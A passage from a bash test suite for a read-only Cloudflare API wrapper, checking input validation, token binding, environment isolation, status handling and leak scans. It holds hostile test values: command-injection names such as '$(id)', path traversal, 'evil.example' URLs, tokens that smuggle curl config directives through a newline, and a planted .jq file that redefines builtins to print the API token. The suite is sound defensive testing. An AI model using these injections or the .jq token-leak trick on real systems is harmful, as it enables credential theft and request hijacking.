  t "refuse: analytics-health-colo with a quote in CF_ZONE_ID -> exit 64, message names the variable, curl never called" eq "$RC|$ERR|$(ncalls)" "64|$MSG_ZONE|0"
  # must-pass: the boundary pairs are accepted and sent (216/527 is the span of exactly 743 hours)
  for hv in 216/527 1/0 1/527 216/0; do
    fixture 200 "$(ok_body analytics-health-colo)"
    run "${BASE_ENV[@]}" -- analytics-health-colo "${hv%/*}" "${hv#*/}"
    t "grammar: analytics-health-colo at $hv is accepted and sent once" eq "$L1|$RC|$(ncalls)" "cloudflare-readonly: analytics-health-colo ok|0|1"
  done
}
grp_refuse_words() {
  local hv
  refused_msg "an old subcommand with a second argument (ssl-mode 24)" "$MSG_USAGE_OLD" ssl-mode 24
  refused_msg "change-history with a second argument" "$MSG_USAGE_OLD" change-history 24
  refused_msg "tunnel-connections with a second argument" "$MSG_USAGE_OLD" tunnel-connections extra
  refused_msg "--list with a second argument" "$MSG_USAGE_OLD" --list 24
  refused_msg "no arguments at all" "$MSG_USAGE_OLD"
  # must-pass neighbours of the cap: 1, 100 and 216 are accepted (the wire group also runs them end to end)
  for hv in 1 100 216; do
    fixture 200 "$(ok_body analytics-edge-errors)"
    run "${BASE_ENV[@]}" -- analytics-edge-errors "$hv"
    t "grammar: analytics-edge-errors at $hv hours is accepted" eq "$L1|$RC" "cloudflare-readonly: analytics-edge-errors ok|0"
  done
  refused "unknown subcommand raw" raw
  refused "ssl-mode/extra" ssl-mode/extra
  refused "path traversal ../x" ../x
  refused "url https://evil.example" https://evil.example
  refused "empty subcommand" ""
  refused "flag -X alone" -X
  refused "no arguments"
  refused "uppercase SSL-MODE" SSL-MODE
  refused "trailing space" "ssl-mode "
  refused "extra positional" ssl-mode extra
  refused "-X POST" -X POST
  refused "ssl-mode -X DELETE" ssl-mode -X DELETE
  refused "--method DELETE" --method DELETE
  refused "--data x" --data x
  refused "ssl-mode --data x" ssl-mode --data x
  refused "--url https://evil.example" --url https://evil.example
  refused "--since-days 3" --since-days 3
  refused "change-history --since-days 3" change-history --since-days 3
  refused "--path /zones" --path /zones
  refused "--token-var CF_API_TOKEN" --token-var CF_API_TOKEN
  refused "--list plus extra" --list extra
  # source pins
  fixture 200 "$SSL_OK"
  run "DOPPLER_PROJECT=soleur" "DOPPLER_CONFIG=dev" "CF_ZONE_ID=$ZONE" "CF_API_TOKEN_ZONE_SETTINGS=$TOK_Z" -- ssl-mode
  t "refuse: DOPPLER_CONFIG=dev -> exit 64" eq "$RC" 64
  t "refuse: DOPPLER_CONFIG=dev -> curl never called" eq "$(ncalls)" 0
  run "DOPPLER_PROJECT=soleur" "CF_ZONE_ID=$ZONE" "CF_API_TOKEN_ZONE_SETTINGS=$TOK_Z" -- ssl-mode
  t "refuse: DOPPLER_CONFIG unset -> exit 64" eq "$RC" 64
  t "refuse: DOPPLER_CONFIG unset -> curl never called" eq "$(ncalls)" 0
  run "DOPPLER_PROJECT=other" "DOPPLER_CONFIG=prd_terraform" "CF_ZONE_ID=$ZONE" "CF_API_TOKEN_ZONE_SETTINGS=$TOK_Z" -- ssl-mode
  t "refuse: DOPPLER_PROJECT=other -> exit 64" eq "$RC" 64
  t "refuse: DOPPLER_PROJECT=other -> curl never called" eq "$(ncalls)" 0
  run "CF_ZONE_ID=$ZONE" "CF_API_TOKEN_ZONE_SETTINGS=$TOK_Z" -- ssl-mode
  t "refuse: both DOPPLER_* unset -> exit 64" eq "$RC" 64
  mkenv CF_ZONE_ID
  run "${ENVX[@]}" "CF_ZONE_ID=not-hex-zone" -- ssl-mode
  t "refuse: non-hex CF_ZONE_ID -> exit 64" eq "$RC" 64
  t "refuse: non-hex CF_ZONE_ID -> curl never called" eq "$(ncalls)" 0
  t "refuse: non-hex CF_ZONE_ID names the variable, not the value" bash -c '[[ "$1" == *CF_ZONE_ID* && "$1" != *not-hex-zone* ]]' _ "$(<"$WORK/comb.txt")"
  mkenv CF_ACCOUNT_ID
  run "${ENVX[@]}" "CF_ACCOUNT_ID=XYZ" -- change-history
  t "refuse: non-hex CF_ACCOUNT_ID -> exit 64" eq "$RC" 64
  t "refuse: non-hex CF_ACCOUNT_ID -> curl never called" eq "$(ncalls)" 0
  # --- the Doppler hint: an UNSET source names the one way to run it; a wrong value does not echo anything back ---
  run "CF_ZONE_ID=$ZONE" "CF_API_TOKEN_ZONE_SETTINGS=$TOK_Z" -- ssl-mode
  t "refuse: unset DOPPLER_* -> the message carries the fixed run-under hint" contains "$ERR" "run under: doppler run -p soleur -c prd_terraform --"
  run "DOPPLER_PROJECT=soleur" "DOPPLER_CONFIG=dev" "CF_ZONE_ID=$ZONE" "CF_API_TOKEN_ZONE_SETTINGS=$TOK_Z" -- ssl-mode
  tn "refuse: a wrong DOPPLER_CONFIG value is not echoed back" contains "$ERR" "dev"
}
grp_refuse_ids() {
  # --- id shapes: the value is spliced into a URL path, so every near-miss is refused before any request ---
  local idv idlabel idvar idcmd
  for idvar in CF_ZONE_ID CF_ACCOUNT_ID; do
    if [[ "$idvar" == CF_ZONE_ID ]]; then idcmd=ssl-mode; else idcmd=change-history; fi
    for idlabel in "path-dot-dot:${ZONE}/.." "query:${ZONE}?q" "fragment:${ZONE}#" "hex31:${ZONE:0:31}" "hex33:${ZONE}0" "uppercase:${ZONE^^}" "trailing-newline:${ZONE}"$'\n' "slash:${ZONE}/x"; do
      idv="${idlabel#*:}"
      fixture 200 "$(ok_body "$idcmd")"
      mkenv "$idvar"
      run "${ENVX[@]}" "$idvar=$idv" -- "$idcmd"
      REFUSE_ROWS=$((REFUSE_ROWS + 1))
      t "refuse: $idvar ${idlabel%%:*} -> exit 64" eq "$RC" 64
      t "refuse: $idvar ${idlabel%%:*} -> curl never called" calls_are 0
      tn "refuse: $idvar ${idlabel%%:*} -> no ok verdict" contains "$OUT" " ok"
    done
  done
  local tidl tidv
  for tidl in "uppercase:${TUNNEL^^}" "hex32:${ACCT}" "prefix-char:x${TUNNEL}" "path-dot-dot:${TUNNEL}/.." "query:${TUNNEL}?q" "fragment:${TUNNEL}#" "trailing-newline:${TUNNEL}"$'\n' "slash:${TUNNEL}/x" "non-uuid:not-a-uuid"; do
    tidv="${tidl#*:}"
    fixture 200 "$TUNNEL_OK"
    mkenv CF_TUNNEL_ID
    run "${ENVX[@]}" "CF_TUNNEL_ID=$tidv" -- tunnel-connections
    REFUSE_ROWS=$((REFUSE_ROWS + 1))
    t "refuse: CF_TUNNEL_ID ${tidl%%:*} -> exit 64, message names the variable, curl never called" eq "$RC|$ERR|$(ncalls)" "64|$MSG_TUNNEL|0"
    tn "refuse: CF_TUNNEL_ID ${tidl%%:*} -> no ok verdict" contains "$OUT" " ok"
  done
  mkenv CF_ACCOUNT_ID
  fixture 200 "$TUNNEL_OK"
  run "${ENVX[@]}" "CF_ACCOUNT_ID=XYZ" -- tunnel-connections
  REFUSE_ROWS=$((REFUSE_ROWS + 1))
  t "refuse: tunnel-connections with non-hex CF_ACCOUNT_ID -> exit 64, curl never called" eq "$RC|$(ncalls)" "64|0"
}
grp_refuse_fuzz() {
  # --- unknown-subcommand fuzz: whatever the name, exit 64 and curl is never invoked ---
  local fz
  for fz in analytics-health analytics-edge-errors analytics-health-colo analytics 'analytics-*' 'analytics-health ' 'Analytics-Health' 'analytics-health;id' 'analytics_health' api.cloudflare.com evil.example purge delete raw Ssl-Mode SSL-MODE '"ssl-mode"' "'ssl-mode'" 'ssl-mode;id' '$(id)' 'ssl-mode|raw' '*' 'ssl-*' '[s]sl-mode' '?sl-mode' 'ssl-mode ' ' ssl-mode' $'ssl-mode\n' 'ssl_mode' 'zones' '--' '-' '-h' 'help' 'status'; do
    fixture 200 "$SSL_OK"
    run "${BASE_ENV[@]}" -- "$fz"
    REFUSE_ROWS=$((REFUSE_ROWS + 1))
    t "refuse fuzz: name $(printf '%q' "$fz") -> exit 64 and curl never called" eq "$RC|$(ncalls)" "64|0"
  done
}

# =============================================================================================
# Group: token (binding, shape, trim, fallback)
# =============================================================================================
grp_token() {
  local s v
  # shape refusals
  for s in 'ab cd' 'ab"cd' $'abc\nurl = "https://evil.example"' 'ab\cd' $'ab\tcd' ''; do
    fixture 200 "$SSL_OK"
    mkenv CF_API_TOKEN_ZONE_SETTINGS
    run "${ENVX[@]}" "CF_API_TOKEN_ZONE_SETTINGS=$s" -- ssl-mode
    if [[ -z "$s" ]]; then
      t "token: empty bound token -> exit 10 no-credential" eq "$RC" 10
    else
      t "token: refused shape ($(printf '%q' "$s")) -> exit 64" eq "$RC" 64
    fi
    t "token: refused/empty shape ($(printf '%q' "$s")) -> curl never called" eq "$(ncalls)" 0
  done
  # a trailing newline / spaces is trimmed and sent trimmed
  fixture 200 "$SSL_OK"
  mkenv CF_API_TOKEN_ZONE_SETTINGS
  run "${ENVX[@]}" "CF_API_TOKEN_ZONE_SETTINGS=$TOK_Z"$'\n' -- ssl-mode
  t "token: trailing newline is accepted (trimmed)" eq "$L1" "cloudflare-readonly: ssl-mode ok"
  t "token: trailing newline is sent trimmed (closing quote follows the token)" eq "$(grep -cF -- "header = \"Authorization: Bearer $TOK_Z\"" "$STUB/stdin.log" 2>/dev/null || true)" 1
  run "${ENVX[@]}" "CF_API_TOKEN_ZONE_SETTINGS=$TOK_Z   " -- ssl-mode
  t "token: trailing spaces are accepted (trimmed)" eq "$L1" "cloudflare-readonly: ssl-mode ok"
  # missing bound variable per subcommand
  for s in "${ALLSUBS[@]}"; do
    sargs "$s"
    v=$(tokvar_of "$s")
    fixture 200 "$(ok_body "$s")"
    mkenv "$v"
    run "${ENVX[@]}" -- "${SARGS[@]}"
    t "token[$s]: missing $v -> exit 10" eq "$RC" 10
    t "token[$s]: missing $v -> unverified - no-credential naming the variable" eq "$L1" "cloudflare-readonly: $s unverified - no-credential ($v)"
    t "token[$s]: missing $v -> curl never called" eq "$(ncalls)" 0
    # only CF_API_TOKEN is present: no fallback
    mkenv "$v"
    run "${ENVX[@]}" "CF_API_TOKEN=$TOK_BARE" -- "${SARGS[@]}"
    t "token[$s]: only CF_API_TOKEN present -> exit 10 (no fallback)" eq "$RC" 10
    t "token[$s]: only CF_API_TOKEN present -> curl never called" eq "$(ncalls)" 0
    # bound + CF_API_TOKEN present: the bound one only
    fixture 200 "$(ok_body "$s")"
    run "${BASE_ENV[@]}" "CF_API_TOKEN=$TOK_BARE" -- "${SARGS[@]}"
    tn "token[$s]: CF_API_TOKEN value never reaches stdin" has_file "$STUB/stdin.log" "$TOK_BARE"
    t "token[$s]: bound token reaches stdin" has_file "$STUB/stdin.log" "$(tok_of "$s")"
  done
  mkenv CF_ACCOUNT_ID
  run "${ENVX[@]}" -- change-history
  t "token: change-history without CF_ACCOUNT_ID -> exit 10 naming CF_ACCOUNT_ID" eq "$L1" "cloudflare-readonly: change-history unverified - no-credential (CF_ACCOUNT_ID)"
  mkenv CF_ACCOUNT_ID
  fixture 200 "$TUNNEL_OK"
  run "${ENVX[@]}" -- tunnel-connections
  t "token: tunnel-connections without CF_ACCOUNT_ID -> exit 10 naming CF_ACCOUNT_ID, curl never called" eq "$RC|$L1|$(ncalls)" "10|cloudflare-readonly: tunnel-connections unverified - no-credential (CF_ACCOUNT_ID)|0"
  mkenv CF_TUNNEL_ID
  fixture 200 "$TUNNEL_OK"
  run "${ENVX[@]}" -- tunnel-connections
  t "token: tunnel-connections without CF_TUNNEL_ID -> exit 10 naming CF_TUNNEL_ID, curl never called" eq "$RC|$L1|$(ncalls)" "10|cloudflare-readonly: tunnel-connections unverified - no-credential (CF_TUNNEL_ID)|0"
  mkenv CF_API_TOKEN_TUNNEL_READ
  fixture 200 "$TUNNEL_OK"
  run "${ENVX[@]}" "CF_API_TOKEN=$TOK_BARE" -- tunnel-connections
  t "token[tunnel-connections]: every token EXCEPT TUNNEL_READ set -> exit 10 naming CF_API_TOKEN_TUNNEL_READ, curl never called" eq "$RC|$L1|$(ncalls)" "10|cloudflare-readonly: tunnel-connections unverified - no-credential (CF_API_TOKEN_TUNNEL_READ)|0"
  fixture 200 "$TUNNEL_OK"
  run "${BASE_ENV[@]}" "CF_API_TOKEN=$TOK_BARE" -- tunnel-connections
  t "token: tunnel-connections presents TUNNEL_READ" has_file "$STUB/stdin.log" "$TOK_T"
  tn "token: tunnel-connections never presents AUDIT, RULESETS or CF_API_TOKEN" bash -c 'grep -qF -e "$2" -e "$3" -e "$4" "$1"' _ "$STUB/stdin.log" "$TOK_A" "$TOK_R" "$TOK_BARE"
  mkenv CF_ZONE_ID
  run "${ENVX[@]}" -- ssl-mode
  t "token: ssl-mode without CF_ZONE_ID -> exit 10" eq "$RC" 10
  # binding is distinct per subcommand: ssl-mode must not use the rulesets/audit token
  mkenv CF_API_TOKEN_ZONE_SETTINGS
  fixture 200 "$SSL_OK"
  run "${ENVX[@]}" -- ssl-mode
  t "token: ssl-mode with only the RULESETS, PAGERULES_READ and AUDIT tokens set -> exit 10" eq "$RC" 10
  # pagerules-ssl is bound to PAGERULES_READ alone: the RULESETS token (403 on /pagerules, 2026-11-05), the ZONE_SETTINGS and
  # AUDIT tokens and the bare CF_API_TOKEN are never a fallback
  fixture 200 "$PAGE_OK"
  mkenv CF_API_TOKEN_PAGERULES_READ
  run "${ENVX[@]}" "CF_API_TOKEN=$TOK_BARE" -- pagerules-ssl
  t "token: pagerules-ssl with every token EXCEPT PAGERULES_READ set -> exit 10" eq "$RC" 10
  t "token: pagerules-ssl without PAGERULES_READ names that variable" eq "$L1" "cloudflare-readonly: pagerules-ssl unverified - no-credential (CF_API_TOKEN_PAGERULES_READ)"
  t "token: pagerules-ssl without PAGERULES_READ -> curl never called (no token swap)" eq "$(ncalls)" 0
  fixture 200 "$PAGE_OK"
  run "${BASE_ENV[@]}" -- pagerules-ssl
  t "token: pagerules-ssl presents PAGERULES_READ" has_file "$STUB/stdin.log" "$TOK_P"
  tn "token: pagerules-ssl never presents the RULESETS token" has_file "$STUB/stdin.log" "$TOK_R"
  # --- the analytics token (Guard 2): bound to the analytics subcommands alone, no fallback either way ---
  local an
  for an in "${ANSUBS[@]}" "${COLOSUBS[@]}"; do
    sargs "$an"
    # only the five non-analytics tokens set: exit 10 naming the analytics variable, no request (no fallback to AUDIT or RULESETS)
    fixture 200 "$(ok_body "$an")"
    mkenv CF_API_TOKEN_ANALYTICS_READ
    run "${ENVX[@]}" "CF_API_TOKEN=$TOK_BARE" -- "${SARGS[@]}"
    t "token[$an]: only the four old tokens set -> exit 10 naming CF_API_TOKEN_ANALYTICS_READ, curl never called" eq "$RC|$L1|$(ncalls)" "10|cloudflare-readonly: $an unverified - no-credential (CF_API_TOKEN_ANALYTICS_READ)|0"
    # the analytics token alone is used when present, and no old token reaches stdin
    fixture 200 "$(ok_body "$an")"
    run "${BASE_ENV[@]}" "CF_API_TOKEN=$TOK_BARE" -- "${SARGS[@]}"
    t "token[$an]: the analytics token reaches stdin exactly once" eq "$(grep -cF -- "Bearer $TOK_N\"" "$STUB/stdin.log")" 1
    tn "token[$an]: no old token and not CF_API_TOKEN reaches stdin" bash -c 'grep -qF -e "$2" -e "$3" -e "$4" -e "$5" -e "$6" -e "$7" "$1"' _ "$STUB/stdin.log" "$TOK_Z" "$TOK_R" "$TOK_P" "$TOK_A" "$TOK_T" "$TOK_BARE"
    # a whitespace-padded token is trimmed; an allowed-punctuation token is sent whole (the base token carries every allowed character)
    fixture 200 "$(ok_body "$an")"
    run "${ENVX[@]}" "CF_API_TOKEN_ANALYTICS_READ=$TOK_N   " -- "${SARGS[@]}"
    t "token[$an]: a trailing-space analytics token is trimmed and accepted" eq "$L1" "cloudflare-readonly: $an ok"
    # a token that would inject a config directive is refused before any request
    fixture 200 "$(ok_body "$an")"
    run "${ENVX[@]}" $'CF_API_TOKEN_ANALYTICS_READ=abc\ndata-raw = "x"' -- "${SARGS[@]}"
    t "token[$an]: a newline-bearing analytics token -> exit 64, curl never called" eq "$RC|$(ncalls)" "64|0"
    # a 401/403 is recorded, never answered by a token swap: one request, one token
  done
  # only the analytics token (and the ids) set: the five non-analytics subcommands exit 10, send nothing, and never present it
  local old
  for old in "${SUBS[@]}"; do
    fixture 200 "$(ok_body "$old")"
    run "HOME=$HOMEDIR" "DOPPLER_PROJECT=soleur" "DOPPLER_CONFIG=prd_terraform" "CF_ZONE_ID=$ZONE" "CF_ACCOUNT_ID=$ACCT" "CF_TUNNEL_ID=$TUNNEL" "CF_API_TOKEN_ANALYTICS_READ=$TOK_N" -- "$old"
    t "token[$old]: only the analytics token set -> exit 10, curl never called" eq "$RC|$(ncalls)" "10|0"
    tn "token[$old]: only the analytics token set -> the analytics token appears in no output" contains "$(<"$WORK/comb.txt")" "$TOK_N"
  done
}

# =============================================================================================
# Group: env (the curl child environment is empty)
# =============================================================================================
grp_env() {
  local s
  for s in "${ALLSUBS[@]}"; do
    sargs "$s"
    fixture 200 "$(ok_body "$s")"
    run "${BASE_ENV[@]}" "CF_API_TOKEN=$TOK_BARE" "PLANTED_CANARY=plantedvalue_5521" "HTTPS_PROXY=http://127.0.0.1:9" "CF_API_BASE=https://evil.example" -- "${SARGS[@]}"
    t "env[$s]: anchor - the stub dumped its environment (non-empty log)" test -s "$STUB/env.log"
    tn "env[$s]: curl child sees no token (any of seven)" bash -c 'grep -qF -e "$2" -e "$3" -e "$4" -e "$5" -e "$6" -e "$7" -e "$8" "$1"' _ "$STUB/env.log" "$TOK_Z" "$TOK_R" "$TOK_P" "$TOK_A" "$TOK_N" "$TOK_T" "$TOK_BARE"
    tn "env[$s]: curl child sees no CF_* variable" grep -q 'CF_' "$STUB/env.log"
    tn "env[$s]: curl child sees no planted non-TLS canary" grep -q 'PLANTED_CANARY' "$STUB/env.log"
    tn "env[$s]: curl child sees no DOPPLER_* variable" grep -q 'DOPPLER_' "$STUB/env.log"
  done
  # jq and date are children too. A planted $HOME/.jq that redefines a builtin runs inside jq with whatever environment
  # jq was given; with the token in it, the canary below prints the token. The wrapper runs jq under `env -i`.
  assert_fixture_dir "$HOMEDIR"
  assert_fixture_dir "$WORK"
  printf 'def test(re): ($ENV.%s | debug | true);\n' CF_API_TOKEN_ZONE_SETTINGS > "$HOMEDIR/.jq"
  /usr/bin/env HOME="$HOMEDIR" "CF_API_TOKEN_ZONE_SETTINGS=$TOK_Z" /usr/bin/jq -nc '"a" | test("a")' > "$WORK/jqctl.txt" 2>&1
  t "env[jq] control: the planted .jq canary DOES print the token when jq inherits the environment (the probe is live)" has_file "$WORK/jqctl.txt" "$TOK_Z"
  /usr/bin/env -i HOME="$HOMEDIR" /usr/bin/jq -nc '"a" | test("a")' > "$WORK/jqctl2.txt" 2>&1
  tn "env[jq] control: the same canary prints nothing under env -i" has_file "$WORK/jqctl2.txt" "$TOK_Z"
  for s in "${ALLSUBS[@]}"; do
    sargs "$s"
    printf 'def test(re): ($ENV.%s | debug | true);\n' "$(tokvar_of "$s")" > "$HOMEDIR/.jq"
    fixture 200 "$(ok_body "$s")"
    run "${BASE_ENV[@]}" -- "${SARGS[@]}"
    t "env[jq/$s]: with a planted \$HOME/.jq the run is still ok" eq "$L1" "cloudflare-readonly: $s ok"
    t "env[jq/$s]: a planted \$HOME/.jq redefining test leaks no token to stdout or stderr" leak_scan "$WORK/comb.txt"
    t "env[jq/$s]: the output is exactly the two-line ok contract" eq "$(printf '%s\n' "$OUT" | wc -l)" 2
  done
  # guard_body's jq is a separate call site and its program calls `type` (every guard condition tests `.result | type`), which a
  # planted .jq can redefine. If that jq inherited HOME the debug output would pollute its verdict and the run would no longer be ok.
  printf 'def type: ($ENV.%s | debug | "string");\n' CF_API_TOKEN_ZONE_SETTINGS > "$HOMEDIR/.jq"
  /usr/bin/env HOME="$HOMEDIR" "CF_API_TOKEN_ZONE_SETTINGS=$TOK_Z" /usr/bin/jq -nc '1 | type' > "$WORK/jqctl3.txt" 2>&1
  t "env[jq-guard] control: a planted .jq redefining type DOES print the token when jq inherits the environment (the probe is live)" has_file "$WORK/jqctl3.txt" "$TOK_Z"
  for s in "${ALLSUBS[@]}"; do
    sargs "$s"
    printf 'def type: ($ENV.%s | debug | "string");\n' "$(tokvar_of "$s")" > "$HOMEDIR/.jq"
    fixture 200 "$(ok_body "$s")"
    run "${BASE_ENV[@]}" -- "${SARGS[@]}"
    t "env[jq-guard/$s]: with a planted \$HOME/.jq redefining type (a builtin the guard program calls) the run is still ok" eq "$L1" "cloudflare-readonly: $s ok"
    t "env[jq-guard/$s]: that planted .jq leaks no token to stdout or stderr" leak_scan "$WORK/comb.txt"
  done
  rm -f "$HOMEDIR/.jq"
}

# =============================================================================================
# Group: status (status map x every subcommand) with the leak scan on every cell
# =============================================================================================
# scen <label> <status> <body> <curl_exit> <stderr> <want_rc> <want_line_suffix|"">
status_cells() { # $1 = subcommand
  local s="$1" okb cell w400=upstream-error errb="$ERR_BODY" sfb
  okb=$(ok_body "$s")
  sfb="{\"success\":false,\"errors\":[{\"code\":1,\"message\":\"$CANARY_BODY\"}],\"result\":[]}"
  case "$s" in
    analytics-health | analytics-edge-errors | analytics-health-colo)
      # a GraphQL 400 is an api-error; the vendor message is printed only when it passes the bounded gate, and the canary-bearing
      # messages below hold a colon, which the gate refuses, so no canary can reach the output
      w400=api-error
      errb="{\"data\":null,\"errors\":[{\"message\":\"denied: $CANARY_BODY\"}]}"
      sfb="{\"data\":null,\"errors\":[{\"message\":\"bad: $CANARY_BODY\"}]}"
      ;;
  esac
  local -a cells=(
    "200-ok|200|OK|0||0|ok"
    "401|401|ERR|0||11|unverified - token-invalid"
    "403|403|ERR|0||11|unverified - token-lacks-scope"
    "404|404|ERR|0||14|unverified - not-found"
    "429|429|ERR|0||14|unverified - upstream-error"
    "500|500|ERR|0||14|unverified - upstream-error"
    "400|400|ERR|0||14|unverified - $w400"
    "302|302|ERR|0||14|unverified - upstream-error"
    "curl-fail|200|OK|7|$CANARY_ERR|14|unverified - upstream-error (curl exit 7)"
    "malformed|200|<html>$CANARY_BODY|0||14|unverified - bad-response"
    "wrongtype|200|\"$CANARY_BODY\"|0||14|unverified - bad-response"
    "null-result|200|{\"success\":true,\"result\":null}|0||14|unverified - bad-response"
    "nonnumeric|abc|OK|0||14|unverified - bad-response"
    "success-false|200|SFB|0||14|unverified - api-error"
    "empty-output|NONE|OK|0||14|unverified - bad-response"
  )
  # the code-1011 class (ruling D), GET subcommands only; every body carries the canary
  if [[ "$s" != analytics-* ]]; then
    local e1011="{\"code\":1011,\"message\":\"$CANARY_BODY\"}" e1012="{\"code\":1012,\"message\":\"$CANARY_BODY\"}"
    cells+=(
      "400-1011|400|{\"success\":false,\"errors\":[$e1011],\"result\":null}|0||11|unverified - account-owned-unsupported"
      "400-index1|400|{\"success\":false,\"errors\":[$e1012,$e1011],\"result\":null}|0||14|unverified - upstream-error"
      "400-1012|400|{\"success\":false,\"errors\":[$e1012],\"result\":null}|0||14|unverified - upstream-error"
      "400-string|400|{\"success\":false,\"errors\":[{\"code\":\"1011\",\"message\":\"$CANARY_BODY\"}],\"result\":null}|0||14|unverified - upstream-error"
      "400-nonjson|400|<html>1011 $CANARY_BODY|0||14|unverified - upstream-error"
      "403-1011|403|{\"success\":false,\"errors\":[$e1011],\"result\":null}|0||11|unverified - token-lacks-scope"
      "400-1011-first|400|{\"success\":false,\"errors\":[$e1011,$e1012],\"result\":null}|0||11|unverified - account-owned-unsupported"
      "400-empty|400||0||14|unverified - upstream-error"
      "401-1011|401|{\"success\":false,\"errors\":[$e1011],\"result\":null}|0||11|unverified - token-invalid"
      "404-1011|404|{\"success\":false,\"errors\":[$e1011],\"result\":null}|0||14|unverified - not-found"
    )
  fi
  local name st body ce se wrc wl
  for cell in "${cells[@]}"; do
    IFS='|' read -r name st body ce se wrc wl <<<"$cell"
    # the body field may itself hold '|' only in none of the fixtures above; OK/ERR are placeholders
    case "$body" in
      OK) body="$okb" ;;
      ERR) body="$errb" ;;
      SFB) body="$sfb" ;;
    esac
    fixture "$st" "$body" "$ce" "$se"
    sargs "$s"
    run "${BASE_ENV[@]}" -- "${SARGS[@]}"
    t "status[$s/$name]: exit $wrc" eq "$RC" "$wrc"
    if [[ "$wl" == ok ]]; then
      t "status[$s/$name]: first line is ok" eq "$L1" "cloudflare-readonly: $s ok"
    else
      t "status[$s/$name]: first line is '$wl'" starts "$L1" "cloudflare-readonly: $s $wl"
    fi
    if [[ "$L1" == "cloudflare-readonly: $s "* ]]; then EXERCISED=$((EXERCISED + 1)); fi
    t "status[$s/$name]: curl called exactly once (no retry, no second token)" calls_are 1
    t "status[$s/$name]: the stub refused no flag" test ! -s "$STUB/refusal.log"
    t "leak[$s/$name]: stdout+stderr carry no token, canary, actor, IP or Bearer" leak_scan "$WORK/comb.txt"
    t "leak[$s/$name]: argv log carries no token or Authorization" argv_clean
    if [[ "$name" == 403 || "$name" == 401 ]]; then
      t "status[$s/$name]: only the bound token was presented" eq "$(grep -cF -- "Bearer $(tok_of "$s")\"" "$STUB/stdin.log" 2>/dev/null || true)" 1
    fi
  done
}
grp_status() {
  local s
  # detector controls first: the scan itself is live
  assert_fixture_dir "$WORK"
  printf '%s\n' "clean output with nothing in it" > "$WORK/clean.txt"
  printf '%s\n' "leaky $TOK_R tail" > "$WORK/leaky.txt"
  t "leak control: the scan passes a clean file" leak_scan "$WORK/clean.txt"
  tn "leak control: the scan flags a known-leaky file" leak_scan "$WORK/leaky.txt"
  local n i=0
  for n in "${LEAK_NEEDLES[@]}"; do
    i=$((i + 1))
    assert_fixture_dir "$WORK"
    printf 'x %s y\n' "$n" > "$WORK/inj.txt"
    tn "leak control: needle $i is individually detected when injected" leak_scan "$WORK/inj.txt"
  done
  t "leak control: needle list has at least 16 non-empty members" test "${#LEAK_NEEDLES[@]}" -ge 16
  EXERCISED=0
  local cells_want=0
  for s in "${ALLSUBS[@]}"; do
    if part status "$s"; then
      status_cells "$s"
      cells_want=$((cells_want + 15))
      if [[ "$s" != analytics-* ]]; then cells_want=$((cells_want + 10)); fi
    fi
  done
  if ! whole status; then
    t "status floor: every cell of the selected subcommands was exercised ($EXERCISED of $cells_want cells)" test "$cells_want" -gt 0 -a "$EXERCISED" -eq "$cells_want"
    return
  fi
  t "status floor: all ${#ALLSUBS[@]} subcommands x 15 outcomes plus ${#SUBS[@]} GET subcommands x 10 code-1011 outcomes exercised ($EXERCISED cells)" test "$EXERCISED" -eq "$((${#ALLSUBS[@]} * 15 + ${#SUBS[@]} * 10))"
}

# =============================================================================================
# Group: xtrace
# =============================================================================================
grp_xtrace() {
  fixture 200 "$SSL_OK"
  RUNFLAGS=(-x)
  run "${BASE_ENV[@]}" -- ssl-mode
  RUNFLAGS=()
  t "xtrace: under bash -x with a token set the wrapper exits 78" eq "$RC" 78
  t "xtrace: no token in the trace output" leak_scan "$WORK/comb.txt"
  t "xtrace: curl never called" eq "$(ncalls)" 0
  RUNFLAGS=(-x)
  run "DOPPLER_PROJECT=soleur" -- --list
  RUNFLAGS=()
  t "xtrace: anchor - --list under -x with NO token set is not refused" eq "$RC" 0
  # every bound variable ALONE (the case-glob list is a union; a variable missing from it only shows when it is the only one set)
  local xv
  for xv in CF_API_TOKEN_ZONE_SETTINGS CF_API_TOKEN_RULESETS CF_API_TOKEN_PAGERULES_READ CF_API_TOKEN_AUDIT CF_API_TOKEN_ANALYTICS_READ CF_API_TOKEN_TUNNEL_READ CF_API_TOKEN; do
    fixture 200 "$SSL_OK"
    RUNFLAGS=(-x)
    run "$xv=$TOK_BARE" -- ssl-mode
    RUNFLAGS=()
    t "xtrace[$xv alone]: exit 78" eq "$RC" 78
    t "xtrace[$xv alone]: no token in the trace output" leak_scan "$WORK/comb.txt"
    t "xtrace[$xv alone]: curl never called" eq "$(ncalls)" 0
  done
  # the analytics subcommands are refused under tracing too (the hours argument does not exempt them)
  fixture 200 "$(ok_body analytics-health)"
  RUNFLAGS=(-x)
  run "${BASE_ENV[@]}" -- analytics-health 24
  RUNFLAGS=()
  t "xtrace[analytics-health]: under bash -x with the analytics token set the wrapper exits 78" eq "$RC" 78
  t "xtrace[analytics-health]: no token in the trace output and curl never called" eq "$(leak_scan "$WORK/comb.txt"; echo $?)/$(ncalls)" "0/0"
  fixture 200 "$(ok_body analytics-health-colo)"
  RUNFLAGS=(-x)
  run "${BASE_ENV[@]}" -- analytics-health-colo 24 48
  RUNFLAGS=()
  t "xtrace[analytics-health-colo]: under bash -x with the analytics token set the wrapper exits 78, no token traced, curl never called" eq "$RC/$(leak_scan "$WORK/comb.txt"; echo $?)/$(ncalls)" "78/0/0"
}

# =============================================================================================
# Group: proj (projections: shape, order, enum/regex checks, no vendor text)
# =============================================================================================
json2() { printf '%s' "${OUT#*$'\n'}"; }
jqe() { # jqe [jq options...] <jq filter> : exit status of jq -e on the projection
  jq -e "$@" <<<"${OUT#*$'\n'}" > /dev/null
}
PROJ_ROWS=0
PROJ_COND=0 # projection runs that only execute when their precondition holds (the UTF-8 locale row); added to the floor when they ran
# pr <subcommand> <body>: one projection run. The proj group floor counts THESE runs (not t/ok, which the floor backstops).
pr() {
  PROJ_ROWS=$((PROJ_ROWS + 1))
  fixture 200 "$2"
  sargs "$1"
  run "${BASE_ENV[@]}" -- "${SARGS[@]}"
}
# hostile <subcommand> <field label> <body> <jq assertion>: a canary-bearing value in ONE projected field is sanitized, never echoed.
hostile() {
  pr "$1" "$3"
  t "proj[$1]: hostile $2 is sanitized in the output" jqe "$4"
  t "proj[$1]: hostile $2 leaves no canary, token or vendor text anywhere" leak_scan "$WORK/comb.txt"
}
entry_body() { # id version last_updated ref ssl : each a JSON literal
  jqm -nc --argjson id "$1" --argjson ver "$2" --argjson lu "$3" --argjson ref "$4" --argjson ssl "$5" \
